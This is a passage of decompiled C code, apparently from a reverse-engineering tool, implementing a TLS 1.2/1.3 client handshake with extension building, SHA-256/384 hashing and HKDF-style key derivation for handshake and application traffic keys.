            *(undefined1 *)((long)&uStack_1406e + uVar28 + 1) = 0xb;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 2) = 0;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 3) = 9;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 4) = 8;
            uVar54 = uVar24;
            if (uVar24 < 0x1000) {
              uVar54 = 0x1000;
            }
            uVar28 = uVar28 + 0xf;
            FUN_00446700((long)&uStack_1406e + lVar45,"http/1.1",8,uVar54 - uVar24);
          }
          break;
        case 0x12:
          uVar30 = 0x12;
          *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
          goto LAB_0040cb18;
        case 0x15:
          lVar45 = *(long *)(&DAT_004d7548 + (long)(int)uVar44 * 0x118);
          if (uVar28 - uVar37 < lVar45 - 4U) {
            *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
            lVar45 = uVar37 + (lVar45 - 4U);
            lVar32 = lVar45 - uVar28;
            *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = 0x15;
            *(char *)((long)&uStack_1406e + uVar28) = (char)((ulong)lVar32 >> 8);
            uVar24 = uVar28 + 4;
            *(char *)((long)&uStack_1406e + uVar28 + 1) = (char)lVar32;
            uVar28 = uVar24;
            if (uVar24 < 0x1000) {
              uVar28 = 0x1000;
            }
            FUN_00446740((long)&uStack_14070 + uVar24,0,lVar32,uVar28 - uVar24);
            uVar28 = lVar45 + 4;
          }
          break;
        case 0x17:
          uVar30 = 0x17;
          *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
          goto LAB_0040cb18;
        case 0x1b:
          *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
          *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = 0x1b;
          uVar20 = *(uint *)(&DAT_004d7564 + (long)(int)uVar44 * 0x118);
          *(char *)((long)&uStack_1406e + uVar28) = (char)(uVar20 >> 7);
          cVar4 = (char)uVar20 * '\x02';
          *(char *)((long)&uStack_1406e + uVar28 + 1) = cVar4 + '\x01';
          *(char *)((long)&uStack_1406e + uVar28 + 2) = cVar4;
          lVar32 = (long)&uStack_14070 + uVar28;
          for (lVar45 = 0; (int)lVar45 < (int)uVar20; lVar45 = lVar45 + 1) {
            uVar30 = puVar53[lVar45 + 0xb0];
            *(undefined1 *)(lVar32 + 5) = 0;
            *(undefined1 *)(lVar32 + 6) = uVar30;
            lVar32 = lVar32 + 2;
          }
          uVar20 = uVar20 & ((int)uVar20 >> 0x1f ^ 0xffffffffU);
          lVar45 = 5;
LAB_0040ce60:
          uVar28 = uVar28 + lVar45 + (ulong)uVar20 * 2;
          break;
        case 0x1c:
          *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
          *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = 0x1c;
          *(undefined1 *)((long)&uStack_1406e + uVar28) = 0;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 1) = 2;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 2) = 0x40;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 3) = 1;
          goto LAB_0040cc78;
        case 0x22:
          *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
          *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = 0x22;
          *(undefined1 *)((long)&uStack_1406e + uVar28) = 0;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 1) = 4;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 2) = 0;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 3) = 2;
          lVar45 = uVar28 + 7;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 4) = 4;
          uVar28 = uVar28 + 8;
          *(undefined1 *)((long)&uStack_14070 + lVar45) = 3;
          break;
        case 0x23:
          uVar30 = 0x23;
          *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
LAB_0040cb18:
          *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = uVar30;
          *(undefined1 *)((long)&uStack_1406e + uVar28) = 0;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 1) = 0;
          uVar28 = uVar28 + 4;
          break;
        case 0x2b:
          *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
          iVar27 = *(int *)(&DAT_004d757c + (long)(int)uVar44 * 0x118);
          *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = 0x2b;
          *(undefined1 *)((long)&uStack_1406e + uVar28) = 0;
          cVar4 = ((iVar27 != 0) + '\x02') * '\x02';
          *(char *)((long)&uStack_1406e + uVar28 + 1) = cVar4 + '\x01';
          *(char *)((long)&uStack_1406e + uVar28 + 2) = cVar4;
          lVar45 = uVar28 + 5;
          if (iVar27 != 0) {
            uStack_148a4._0_1_ = (undefined1)uVar15;
            *(char *)((long)&uStack_1406e + uVar28 + 3) = (char)((ushort)uVar15 >> 8);
            lVar45 = uVar28 + 7;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 4) = (undefined1)uStack_148a4;
          }
          *(undefined1 *)((long)&uStack_14070 + lVar45) = 3;
          *(undefined1 *)((long)&uStack_14070 + lVar45 + 1) = 4;
          *(undefined1 *)((long)&uStack_1406e + lVar45) = 3;
          *(undefined1 *)((long)&uStack_1406e + lVar45 + 1) = 3;
          uVar28 = lVar45 + 4;
          break;
        case 0x2d:
          *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
          *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = 0x2d;
          *(undefined1 *)((long)&uStack_1406e + uVar28) = 0;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 1) = 2;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 2) = 1;
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 3) = 1;
LAB_0040cc78:
          uVar28 = uVar28 + 6;
          break;
        case 0x33:
          *(undefined1 *)((long)&uStack_14070 + uVar28) = 0;
          lVar45 = uVar28 + 6;
          iVar27 = *(int *)(&DAT_004d7578 + (long)(int)uVar44 * 0x118);
          *(undefined1 *)((long)&uStack_14070 + uVar28 + 1) = 0x33;
          *(undefined1 *)((long)&uStack_1406e + uVar28) = 0;
          cVar4 = (iVar27 != 0) * '$';
          *(char *)((long)&uStack_1406e + uVar28 + 1) = cVar4 + '&';
          *(undefined1 *)((long)&uStack_1406e + uVar28 + 2) = 0;
          *(char *)((long)&uStack_1406e + uVar28 + 3) = cVar4 + '$';
          if (iVar27 != 0) {
            *(undefined1 *)((long)&uStack_14070 + lVar45) = uVar8;
            *(char *)((long)&uStack_1406e + uVar28 + 5) = (char)uVar14;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 6) = 0;
            *(undefined1 *)((long)&uStack_1406e + uVar28 + 7) = 0x20;
            FUN_0040a488((long)&uStack_14070 + uVar28 + 10,0x20);
            lVar45 = uVar28 + 0x2a;
          }
          *(undefined1 *)((long)&uStack_14070 + lVar45) = 0;
          *(undefined1 *)((long)&uStack_14070 + lVar45 + 1) = 0x1d;
          uVar28 = lVar45 + 4;
          *(undefined1 *)((long)&uStack_1406e + lVar45) = 0;
          *(undefined1 *)((long)&uStack_1406e + lVar45 + 1) = 0x20;
          uVar24 = uVar28;
          if (uVar28 < 0x1000) {
            uVar24 = 0x1000;
          }
          FUN_00446700((long)&uStack_14070 + uVar28,auStack_14538,0x20,uVar24 - uVar28);
          uVar28 = lVar45 + 0x24;
        }
switchD_0040ca5c_caseD_c:
      }
      uVar44 = (uint)uVar28;
      if (0x1000 < uVar28) {
        uVar44 = 0xffffffff;
      }
      *(char *)((long)&uStack_1406e + lVar6 + lVar22) = (char)(uVar28 - uVar37 >> 8);
      *(char *)((long)&uStack_1406e + lVar35 + 1) = (char)(uVar28 - uVar37);
      uStack_13070 = 1;
      uStack_1306e = (ushort)(uVar44 >> 8) & 0xff | (ushort)((uVar44 & 0xff00ff) << 8);
      lVar22 = (long)(int)(uVar44 + 4);
      FUN_00446700(auStack_1306c,&uStack_14070,(long)(int)uVar44,0x1000);
      iVar18 = FUN_0040a3cc(uVar41,0x16,&uStack_13070,lVar22);
      if (iVar18 != -1) {
        uStack_147b0 = 0xbb67ae856a09e667;
        uStack_147a8 = 0xa54ff53a3c6ef372;
        uStack_147a0 = 0x9b05688c510e527f;
        uStack_14798 = 0x5be0cd191f83d9ab;
        uStack_14750 = 0;
        uStack_14748 = 0;
        FUN_00409758(&uStack_147b0,&uStack_13070,lVar22);
        iVar18 = FUN_0040a570(uVar41,&cStack_147f5,&uStack_12068,&uStack_147f0,0x2000);
        if (((iVar18 != -1) && (cStack_147f5 != '\x15')) && (cStack_147f5 == '\x16')) {
          uVar21 = CONCAT62(uStack_147ee,uStack_147f0);
          FUN_00409758(&uStack_147b0,&uStack_12068,uVar21);
          uVar17 = uStack_14748;
          if (((3 < uVar21) && ((char)uStack_12068 == '\x02')) && (uStack_12064 == 0x303)) {
            uVar28 = (ulong)uStack_12044._2_1_;
            uVar47 = uVar28 + 0x28;
            if (uVar47 <= uVar21 - 4) {
              uStack_1488c = (undefined4)uStack_147b0;
              uVar24 = uStack_147b0 >> 0x20;
              uVar49 = uStack_147a8 & 0xffffffff;
              uStack_148a4 = uStack_147a8._4_4_;
              uVar56 = uStack_14798 & 0xffffffff;
              uVar54 = uStack_14798 >> 0x20;
              bVar39 = false;
              uStack_1482c = 0;
              sVar9 = CONCAT11(*(undefined1 *)
                                ((long)&uStack_12064 + (long)(int)(uStack_12044._2_1_ + 0x23)),
                               *(undefined1 *)((long)&uStack_12044 + uVar28 + 4));
              uVar37 = CONCAT11(*(undefined1 *)((long)&uStack_12044 + uVar28 + 6),
                                *(undefined1 *)((long)&uStack_12044 + uVar28 + 7)) + uVar47;
              uStack_144d8 = 0;
              uStack_144d0 = 0;
              uStack_144c8 = 0;
              uStack_144c0 = 0;
              for (uVar28 = uVar47; uVar28 + 4 <= uVar37; uVar28 = uVar28 + 4 + (ulong)uVar44) {
                sVar10 = CONCAT11(*(undefined1 *)((long)&uStack_12064 + uVar28),
                                  *(undefined1 *)((long)&uStack_12064 + uVar28 + 1));
                uVar44 = (uint)CONCAT11(*(undefined1 *)((long)&uStack_12062 + uVar28),
                                        *(undefined1 *)((long)&uStack_12062 + uVar28 + 1));
                if (sVar10 == 0x33 && 0x23 < uVar44) {
                  bVar39 = true;
                  uStack_144d0 = *(undefined8 *)(auStack_12054 + uVar28);
                  uStack_144d8 = *(undefined8 *)(auStack_1205c + uVar28);
                  uStack_144c8 = *(undefined8 *)(auStack_1204c + uVar28);
                  uStack_144c0 = *(undefined8 *)((long)&uStack_12044 + uVar28);
                }
                else if (((sVar10 == 0x10 && 2 < uVar44) && (auStack_1205f[uVar28 - 1] == '\x02'))
                        && (auStack_1205f[uVar28] == 'h')) {
                  uStack_1482c = uStack_1482c | auStack_1205f[uVar28 + 1] == '2';
                }
              }
              if ((ushort)(sVar9 + 0xecffU) < 5) {
                if (bVar39) {
                  uVar25 = uStack_14750;
                  uVar51 = uStack_147a0._4_4_;
                  uVar57 = (undefined4)uStack_147a0;
                  FUN_00401c2c(auStack_14578,&uStack_144b8,&uStack_144d8);
                  auStack_14578[0] = 0;
                  auStack_14578[1] = 0;
                  auStack_14578[2] = 0;
                  auStack_14578[3] = 0;
                  thunk_FUN_00400290(&uStack_14740,&uStack_147b0,0x70);
                  FUN_004097c8(&uStack_14740,&uStack_14498);
                  auStack_14670[0] = 0xe667;
                  auStack_14670[1] = 0x6a09;
                  auStack_14670[2] = 0xae85;
                  auStack_14670[3] = 0xbb67;
                  auStack_14670[4] = 0xf372;
                  auStack_14670[5] = 0x3c6e;
                  auStack_14670[6] = 0xf53a;
                  auStack_14670[7] = 0xa54f;
                  lVar22 = 0;
                  auStack_14670[8] = 0x527f;
                  auStack_14670[9] = 0x510e;
                  auStack_14670[10] = 0x688c;
                  auStack_14670[0xb] = 0x9b05;
                  auStack_14670[0xc] = 0xd9ab;
                  auStack_14670[0xd] = 0x1f83;
                  auStack_14670[0xe] = 0xcd19;
                  auStack_14670[0xf] = 0x5be0;
                  uStack_14610 = 0;
                  uStack_14608 = 0;
                  FUN_004097c8(auStack_14670,&uStack_14478);
                  uStack_14458 = 0;
                  uStack_14454 = 0;
                  uStack_14450 = 0;
                  uStack_1444c = 0;
                  uStack_14448 = 0;
                  uStack_14440 = 0;
                  FUN_0040b448(0,0,&uStack_14458,&uStack_14438);
                  FUN_0040b274(&uStack_14438,"derived",&uStack_14478,0x20,&uStack_14418);
                  FUN_0040b448(&uStack_14418,0x20,&uStack_144b8,&uStack_143f8);
                  uStack_144b8 = 0;
                  uStack_144b0 = 0;
                  uStack_144a8 = 0;
                  uStack_144a0 = 0;
                  FUN_0040b274(&uStack_143f8,"c hs traffic",&uStack_14498,0x20,&uStack_143d8);
                  FUN_0040b274(&uStack_143f8,"s hs traffic",&uStack_14498,0x20,auStack_143b8);
                  uVar26 = 0x20;
                  if (sVar9 == 0x1301) {
                    uVar26 = 0x10;
                  }
                  puVar2 = auStack_143b8 + 4;
                  FUN_0040b274(&uStack_143d8,&DAT_004d465e,0,0,puVar2,uVar26);
                  FUN_0040b274(&uStack_143d8,&DAT_004d4662,0,0,&uStack_14598,0xc);
                  FUN_0040b274(auStack_143b8,&DAT_004d465e,0,0,&uStack_14378,uVar26);
                  FUN_0040b274(auStack_143b8,&DAT_004d4662,0,0,&uStack_14588,0xc);
                  while ((iVar18 = FUN_0040a570(uVar41,&cStack_147f5,&uStack_12068,&uStack_147f0,
                                                0x2000), iVar18 != -1 && (cStack_147f5 != '\x15')))
                  {
                    if (cStack_147f5 == '\x17') {
                      abStack_10068[0] = 0x17;
                      abStack_10068[1] = 3;
                      abStack_10068[2] = 3;
                      uStack_10065 = uStack_147f0 >> 8 | uStack_147f0 << 8;
                      if (sVar9 == 0x1301) {
                        iVar18 = FUN_0040a874(&uStack_14378,0x10,&uStack_14588,lVar22,abStack_10068,
                                              5,&uStack_12068,CONCAT62(uStack_147ee,uStack_147f0));
                      }
                      else {
                        iVar18 = FUN_0040a678(&uStack_14378,&uStack_14588,lVar22,abStack_10068,5,
                                              &uStack_12068);
                      }
                      if (-1 < iVar18) {
                        uVar21 = (ulong)(iVar18 + -1);
                        uStack_147b0 = CONCAT44((int)uVar24,uStack_1488c);
                        uStack_147a8 = CONCAT44(uStack_148a4,(int)uVar49);
                        uStack_147a0 = CONCAT44(uVar51,uVar57);
                        uStack_14798 = CONCAT44((int)uVar54,(int)uVar56);
                        uStack_14750 = uVar25;
                        uStack_14748 = uVar17;
                        FUN_00409758(&uStack_147b0,&uStack_12068);
                        lVar31 = 0;
                        while (uVar47 = lVar31 + 4, uVar47 <= uVar21) {
                          cVar4 = *(char *)((long)&uStack_12068 + lVar31);
                          uVar28 = (ulong)*(byte *)((long)&uStack_12068 + lVar31 + 2) << 8 |
                                   (ulong)*(byte *)((long)&uStack_12068 + lVar31 + 1) << 0x10 |
                                   (ulong)*(byte *)((long)&uStack_12068 + lVar31 + 3);
                          if (((cVar4 == '\b') && (uVar37 = uVar47 + uVar28, uVar37 <= uVar21)) &&
                             (uVar24 = lVar31 + 6, uVar24 <= uVar37)) {
                            uVar54 = CONCAT11(*(undefined1 *)((long)&uStack_12068 + uVar47),
                                              *(undefined1 *)((long)&uStack_12064 + lVar31 + 1)) +
                                     uVar24;
                            if (uVar37 < uVar54) {
                              uVar54 = uVar37;
                            }
                            for (; uVar24 + 4 <= uVar54; uVar24 = uVar24 + 4 + (ulong)uVar44) {
                              uVar44 = (uint)CONCAT11(*(undefined1 *)
                                                       ((long)&uStack_12068 + uVar24 + 2),
                                                      *(undefined1 *)
                                                       ((long)&uStack_12068 + uVar24 + 3));
                              if (((CONCAT11(*(undefined1 *)((long)&uStack_12068 + uVar24),
                                             *(undefined1 *)((long)&uStack_12068 + uVar24 + 1)) ==
                                    0x10 && 4 < uVar44) &&
                                  (*(char *)((long)&uStack_12062 + uVar24) == '\x02')) &&
                                 (*(char *)((long)&uStack_12062 + uVar24 + 1) == 'h')) {
                                uStack_1482c = uStack_1482c | auStack_1205f[uVar24 - 1] == '2';
                              }
                            }
                          }
                          if (uVar28 == 0x20 && cVar4 == '\x14') {
                            thunk_FUN_00400290(&uStack_14740,&uStack_147b0,0x70);
                            FUN_004097c8(&uStack_14740,&uStack_14358);
                            FUN_0040b274(&uStack_143f8,"derived",&uStack_14478,0x20,&uStack_14330);
                            FUN_0040b448(&uStack_14330,0x20,&uStack_14458,auStack_14300);
                            FUN_0040b274(auStack_14300,"c ap traffic",&uStack_14358,0x20,
                                         &uStack_142d0);
                            FUN_0040b274(auStack_14300,"s ap traffic",&uStack_14358,0x20,
                                         &uStack_14290);
                            FUN_0040b274(&uStack_143d8,"finished",0,0,abStack_14250,0x20);
                            thunk_FUN_00400290(&uStack_14740,&uStack_147b0,0x70);
                            FUN_004097c8(&uStack_14740,&uStack_14358);
                            FUN_0040b0e8(abStack_14250,0x20,&uStack_14358,0x20,&uStack_14210);
                            uStack_141d0._4_4_ =
                                 CONCAT13(uStack_1420d,CONCAT12(uStack_1420e,uStack_14210));
                            uStack_141d0._0_4_ = 0x20000014;
                            uStack_141c8 = uStack_1420c;
                            uStack_141c4._0_4_ = (undefined4)uStack_14208;
                            uStack_141c4._4_4_ =
                                 (undefined4)(CONCAT35(auStack_14203[0],uStack_14208) >> 0x20);
                            auStack_141bc[0] = (undefined4)auStack_14203._3_8_;
                            auStack_141bc[1] = SUB84(auStack_14203._3_8_,4);
                            auStack_141bc[2] = (undefined4)auStack_14203._11_8_;
                            auStack_141bc[3] = SUB84(auStack_14203._11_8_,4);
                            uStack_141ac = CONCAT31(uStack_141ac._1_3_,0x16);
                            uStack_145a0 = 0x30317;
                            uStack_1459c = 0x35;
                            if (sVar9 == 0x1301) {
                              FUN_0040ac64(puVar2,0x10,&uStack_14598,0,&uStack_145a0,5,&uStack_141d0
                                           ,0x25,abStack_10068,&iStack_147e0);
                            }
                            else {
                              FUN_0040aa90(puVar2,&uStack_14598,0,&uStack_145a0,5,&uStack_141d0,0x25
                                           ,abStack_10068,&iStack_147e0);
                            }
                            FUN_0040a3cc(uVar41,0x17,abStack_10068,
                                         CONCAT44(iStack_147dc,iStack_147e0));
                            piVar42 = (int *)FUN_00439ba0(0x5098);
                            if (piVar42 == (int *)0x0) goto LAB_0040bec4;
                            *(short *)(piVar42 + 1) = sVar9;
                            *(undefined2 *)((long)piVar42 + 6) = 0x304;
                            *(byte *)(piVar42 + 0x1c) = bStack_147f7;
                            *piVar42 = iVar16;
                            piVar42[0x1d] = uStack_1482c;
                            FUN_0040b274(&uStack_142d0,&DAT_004d465e,0,0,piVar42 + 2,uVar26);
                            FUN_0040b274(&uStack_142d0,&DAT_004d4662,0,0,piVar42 + 10,0xc);
                            FUN_0040b274(&uStack_14290,&DAT_004d465e,0,0,piVar42 + 0xd,uVar26);
                            FUN_0040b274(&uStack_14290,&DAT_004d4662,0,0,piVar42 + 0x15,0xc);
                            piVar42[0x18] = 0;
                            piVar42[0x19] = 0;
                            piVar42[0x1a] = 0;
                            piVar42[0x1b] = 0;
                            piVar42[0x1e] = 0;
                            goto LAB_0040e670;
                          }
                          lVar31 = uVar47 + uVar28;
                        }
                        uStack_1488c = (undefined4)uStack_147b0;
                        lVar22 = lVar22 + 1;
                        uVar24 = uStack_147b0 >> 0x20;
                        uVar49 = uStack_147a8 & 0xffffffff;
                        uStack_148a4 = uStack_147a8._4_4_;
                        uVar56 = uStack_14798 & 0xffffffff;
                        uVar54 = uStack_14798 >> 0x20;
                        uVar17 = uStack_14748;
                        uVar25 = uStack_14750;
                        uVar51 = uStack_147a0._4_4_;
                        uVar57 = (undefined4)uStack_147a0;
                      }
                    }
                  }
                }
              }
              else {
                uVar26 = uStack_14750;
                uVar51 = uStack_147a0._4_4_;
                uVar57 = (undefined4)uStack_147a0;
                iVar18 = FUN_0040a0c0(sVar9,&iStack_147e0);
                if (iVar18 != -1) {
                  uStack_1482c = 0;
                  for (; uVar47 + 4 <= uVar37; uVar47 = uVar47 + 4 + (ulong)uVar44) {
                    uVar44 = (uint)CONCAT11(*(undefined1 *)((long)&uStack_12062 + uVar47),
                                            *(undefined1 *)((long)&uStack_12062 + uVar47 + 1));
                    if (((CONCAT11(*(undefined1 *)((long)&uStack_12064 + uVar47),
                                   *(undefined1 *)((long)&uStack_12064 + uVar47 + 1)) == 0x10 &&
                          4 < uVar44) && (auStack_1205f[uVar47 + 1] == '\x02')) &&
                       ((&cStack_1205d)[uVar47] == 'h')) {
                      uStack_1482c = uStack_1482c | auStack_1205c[uVar47] == '2';
                    }
                  }
                  uStack_14438 = CONCAT53(_auStack_1205f,CONCAT12(cStack_12060,uStack_12062));
                  uStack_14430 = stack0xfffffffffffedfa6;
                  uStack_14428 = stack0xfffffffffffedfae;
                  uStack_14420 = stack0xfffffffffffedfb6;
                  if (iStack_147d8 != 0) {
                    uStack_14680 = 0;
                    uStack_14740 = 0xcbbb9d5dc1059ed8;
                    uStack_14678 = 0;
                    uStack_14738 = 0x629a292a367cd507;
                    uStack_14730 = 0x9159015a3070dd17;
                    uStack_14728 = 0x152fecd8f70e5939;
                    uStack_14720 = 0x67332667ffc00b31;
                    uStack_14718 = 0x8eb44a8768581511;
                    uStack_14710 = 0xdb0c2e0d64f98fa7;
                    uStack_14708 = 0x47b5481dbefa4fa4;
                    FUN_00409ac0(&uStack_14740,&uStack_13070,lVar22);
                    FUN_00409ac0(&uStack_14740,&uStack_12068,uVar21);
                    uStack_14878 = uStack_14740;
                    uStack_14880 = uStack_14738;
                    uStack_14888 = uStack_14730;
                    uStack_14870 = uStack_14728;
                    uStack_14868 = uStack_14720;
                    uStack_14860 = uStack_14718;
                    uStack_14858 = uStack_14710;
                    uStack_14850 = uStack_14708;
                    uStack_14848 = uStack_14680;
                    uStack_14830 = uStack_14678;
                  }
                  uStack_14598 = 0;
                  uStack_14590 = 0;
                  uStack_14330 = 0;
                  uStack_14328 = 0;
                  uStack_14588 = 0;
                  uStack_14320 = 0;
                  uStack_14318 = 0;
                  uStack_14580 = 0;
                  uStack_14310 = 0;
                  uStack_14308 = 0;
                  uStack_143f8 = 0;
                  uStack_143f0 = 0;
                  uStack_143e8 = 0;
                  uStack_143e0 = 0;
                  uStack_143d8 = 0;
                  uStack_143d0 = 0;
                  uStack_143c8 = 0;
                  uStack_143c0 = 0;
                  do {
                    iVar18 = FUN_0040a570(uVar41,&cStack_147f5,&uStack_12068,&uStack_147f0,0x2000);
                    if ((iVar18 == -1) || (cStack_147f5 == '\x15')) goto LAB_0040bec4;
                  } while (cStack_147f5 != '\x16');
                  uVar21 = CONCAT62(uStack_147ee,uStack_147f0);
                  if (iStack_147d8 == 0) {
                    FUN_00409758(&uStack_147b0,&uStack_12068,uVar21);
                    uStack_1488c = (undefined4)uStack_147b0;
                    uVar24 = uStack_147b0 >> 0x20;
                    uVar49 = uStack_147a8 & 0xffffffff;
                    uStack_148a4 = uStack_147a8._4_4_;
                    uVar56 = uStack_14798 & 0xffffffff;
                    uVar54 = uStack_14798 >> 0x20;
                    uVar17 = uStack_14748;
                    uVar26 = uStack_14750;
                    uVar51 = uStack_147a0._4_4_;
                    uVar57 = (undefined4)uStack_147a0;
                  }
                  else {
                    uStack_14740 = uStack_14878;
                    uStack_14738 = uStack_14880;
                    uStack_14730 = uStack_14888;
                    uStack_14728 = uStack_14870;
                    uStack_14720 = uStack_14868;
                    uStack_14718 = uStack_14860;
                    uStack_14710 = uStack_14858;
                    uStack_14708 = uStack_14850;
                    uStack_14680 = uStack_14848;
                    uStack_14678 = uStack_14830;
                    FUN_00409ac0(&uStack_14740,&uStack_12068,uVar21);
                    uStack_14878 = uStack_14740;
                    uStack_14880 = uStack_14738;
                    uStack_14888 = uStack_14730;
                    uStack_14870 = uStack_14728;
                    uStack_14868 = uStack_14720;
                    uStack_14860 = uStack_14718;
                    uStack_14858 = uStack_14710;
                    uStack_14850 = uStack_14708;
                    uStack_14848 = uStack_14680;
                    uStack_14830 = uStack_14678;
                  }
                  uVar47 = uVar21 & 0xffffffff;
                  if ((int)uVar21 < 0x10000) {
                    lVar22 = FUN_00446700(abStack_10068,&uStack_12068,uVar21,0x10000);
                    bVar39 = false;
                    while (iVar18 = (int)uVar47, 3 < iVar18) {
                      uVar21 = (ulong)abStack_10068[2] << 8 | (ulong)abStack_10068[1] << 0x10 |
                               (ulong)(byte)uStack_10065;
                      if ((ulong)(long)iVar18 < uVar21 + 4) break;
                      if (abStack_10068[0] == 0xc) {
                        if ((((0x23 < uVar21) && (uStack_10065._1_1_ == '\x03')) &&
                            (sStack_10063 == 0x1d00)) && (cStack_10061 == ' ')) {
                          uStack_14418 = uStack_10060;
                          uStack_14410 = uStack_10058;
                          uStack_14408 = uStack_10050;
                          uStack_14400 = uStack_10048;
                          bVar39 = true;
                        }
                      }
                      else if (abStack_10068[0] == 0xe) {
                        if (!bVar39) break;
                        FUN_0040a488(auStack_143b8,0x20);
                        lVar22 = (long)iStack_147e0;
                        auStack_143b8[0] = auStack_143b8[0] & 0xfffffffffffffff8;
                        auStack_143b8[3] =
                             auStack_143b8[3] & 0x7fffffffffffffff | 0x4000000000000000;
                        uStack_141d0._0_4_ = 9;
                        uStack_141d0._4_4_ = 0;
                        uStack_141c8 = 0;
                        uStack_141c4._0_4_ = 0;
                        uStack_141c4._4_4_ = 0;
                        auStack_141bc[0] = 0;
                        auStack_141bc[1] = 0;
                        auStack_141bc[2] = 0;
                        FUN_00401c2c(auStack_143b8,auStack_143b8 + 4);
                        FUN_00401c2c(auStack_143b8,&uStack_14378,&uStack_14418);
                        auStack_143b8[0] = 0;
                        auStack_143b8[1] = 0;
                        auStack_143b8[2] = 0;
                        auStack_143b8[3] = 0;
                        uStack_142d0 = uStack_14518;
                        uStack_142c8 = uStack_14510;
                        uStack_142c0 = uStack_14508;
                        uStack_142b8 = uStack_14500;
                        uStack_142b0 = uStack_14438;
                        uStack_142a8 = uStack_14430;
                        uStack_142a0 = uStack_14428;
                        uStack_14298 = uStack_14420;
                        FUN_0040b6e8(iStack_147d8,&uStack_14378,0x20,"master secret",&uStack_142d0,
                                     0x40,&uStack_14330,0x30);
                        uStack_14378 = 0;
                        uStack_14370 = 0;
                        uStack_14368 = 0;
                        uStack_14360 = 0;
                        iVar18 = iStack_147e0 + 0xc;
                        if (iStack_147dc != 0) {
                          iVar18 = iStack_147e0 + 4;
                        }
                        uStack_14290 = (undefined4)uStack_14438;
                        uStack_1428c = (undefined4)((ulong)uStack_14438 >> 0x20);
                        uStack_14288 = (undefined4)uStack_14430;
                        uStack_14284 = (undefined4)((ulong)uStack_14430 >> 0x20);
                        uStack_14280 = uStack_14428;
                        uStack_14278 = uStack_14420;
                        uStack_14270 = uStack_14518;
                        uStack_14268 = uStack_14510;
                        uStack_14260 = uStack_14508;
                        uStack_14258 = uStack_14500;
                        uStack_141d0._0_4_ = 0;
                        uStack_141d0._4_4_ = 0;
                        uStack_141c8 = 0;
                        uStack_141c4._0_4_ = 0;
                        uStack_141c4._4_4_ = 0;
                        auStack_141bc[0] = 0;
                        auStack_141bc[1] = 0;
                        auStack_141bc[2] = 0;
                        auStack_141bc[3] = 0;
                        uStack_141ac = 0;
                        uStack_141a8 = 0;
                        uStack_141a0 = 0;
                        uStack_14198 = 0;
                        uStack_14190 = 0;
                        uStack_14188 = 0;
                        uStack_14180 = 0;
                        uStack_14178 = 0;
                        FUN_0040b6e8(iStack_147d8,&uStack_14330,0x30,"key expansion",&uStack_14290,
                                     0x40,&uStack_141d0,(long)(iVar18 * 2));
                        FUN_00446700(&uStack_143f8,&uStack_141d0,lVar22,0x20);
                        FUN_00446700(&uStack_143d8,(long)&uStack_141d0 + lVar22,lVar22,0x20);
                        lVar31 = (long)(iStack_147e0 << 1);
                        uVar3 = *(undefined4 *)((long)&uStack_141d0 + lVar31);
                        if (iStack_147dc == 0) {
                          uStack_14590 = *(undefined4 *)
                                          ((long)&uStack_141c8 + (long)(iStack_147e0 << 1));
                          uStack_14598 = *(undefined8 *)((long)&uStack_141d0 + lVar31);
                          uStack_14588 = *(undefined8 *)((long)&uStack_141d0 + lVar31 + 0xc);
                          uStack_14580 = *(undefined4 *)((long)auStack_141bc + lVar31);
                          uVar46 = *(undefined4 *)((long)&uStack_141d0 + lVar31 + 0xc);
                        }
                        else {
                          uVar46 = *(undefined4 *)((long)&uStack_141d0 + lVar31 + 4);
                        }
                        uStack_14358 = 0x21000010;
                        uStack_14354 = 0x20;
                        uStack_14353 = auStack_143b8[4];
                        uStack_1434b = uStack_14390;
                        uStack_14343 = uStack_14388;
                        uStack_1433b = uStack_14380;
                        if (iStack_147d8 == 0) {
                          uStack_147b0 = CONCAT44((int)uVar24,uStack_1488c);
                          uStack_147a8 = CONCAT44(uStack_148a4,(int)uVar49);
                          uStack_147a0 = CONCAT44(uVar51,uVar57);
                          uStack_14798 = CONCAT44((int)uVar54,(int)uVar56);
                          uStack_14750 = uVar26;
                          uStack_14748 = uVar17;
                          FUN_00409758(&uStack_147b0,&uStack_14358,0x25);
                          uStack_1488c = (undefined4)uStack_147b0;
                          uVar24 = uStack_147b0 >> 0x20;
                          uVar49 = uStack_147a8 & 0xffffffff;
                          uStack_148a4 = uStack_147a8._4_4_;
                          uVar56 = uStack_14798 & 0xffffffff;
                          uVar54 = uStack_14798 >> 0x20;
                          uVar17 = uStack_14748;
                          uVar26 = uStack_14750;
                          uVar51 = uStack_147a0._4_4_;
                          uVar57 = (undefined4)uStack_147a0;
                        }
                        else {
                          uStack_14740 = uStack_14878;
                          uStack_14738 = uStack_14880;
                          uStack_14730 = uStack_14888;
                          uStack_14728 = uStack_14870;
                          uStack_14720 = uStack_14868;
                          uStack_14718 = uStack_14860;
                          uStack_14710 = uStack_14858;
